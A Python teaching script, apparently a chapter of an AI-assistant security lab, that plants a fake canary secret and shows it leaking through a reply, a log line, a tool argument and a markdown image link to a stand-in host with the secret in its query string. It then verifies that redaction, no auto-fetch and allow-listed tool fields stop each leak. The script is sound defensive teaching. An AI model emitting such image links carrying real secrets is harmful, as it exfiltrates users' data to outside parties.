"""Chapter 9: a fake canary must not leave via reply, link, tool argument, or log. [SIM]"""
from canary_checks import CANARY, redact, contains_canary
from render import render_reply
from tools import issue_refund, safe_tool_args
from session import make_session

def main():
    planted = CANARY
    print("planted canary (fake):", planted)
    # Broken: the canary is echoed on four routes.
    reply = f"Contact support and mention {planted}."
    link_text = f"![x](https://example.invalid/pixel?k={planted})"
    tool_arg = planted
    log_line = f"refund debug key={planted}"
    broken = {
        "reply": contains_canary(reply),
        "link": contains_canary(link_text),
        "tool_arg": contains_canary(tool_arg),
        "log": contains_canary(log_line),
    }
    print("before controls:", broken)
    # Controls: redact at the sink; renderer does not fetch; tool args are allowlisted fields only.
    safe_reply = redact(reply)
    safe_render = render_reply(redact(link_text), auto_fetch=False)
    # Tool arguments: only an order id is accepted, never a free-form secret. The allow-list
    # is asked about the canary; "used" is true only if that argument would have been accepted.
    session = make_session("asha", "refund_request", "2001")
    canary_arg_accepted, _ = safe_tool_args({"order_id": tool_arg})
    safe_tool = issue_refund(session, "2001")
    safe_log = redact(log_line)
    held = {
        "reply": contains_canary(safe_reply),
        "link_fetched": bool(safe_render["fetched"]),
        "link_text": contains_canary(safe_render["body"]),
        "link_url": any(contains_canary(u) for u in safe_render["urls"]),
        "tool_arg_used": canary_arg_accepted,
        "log": contains_canary(safe_log),
    }
    print("after controls:", held)
    print("hidden context should not have held this canary; the lab plants it to test the exits.")
    return held

if __name__ == "__main__":
    main()
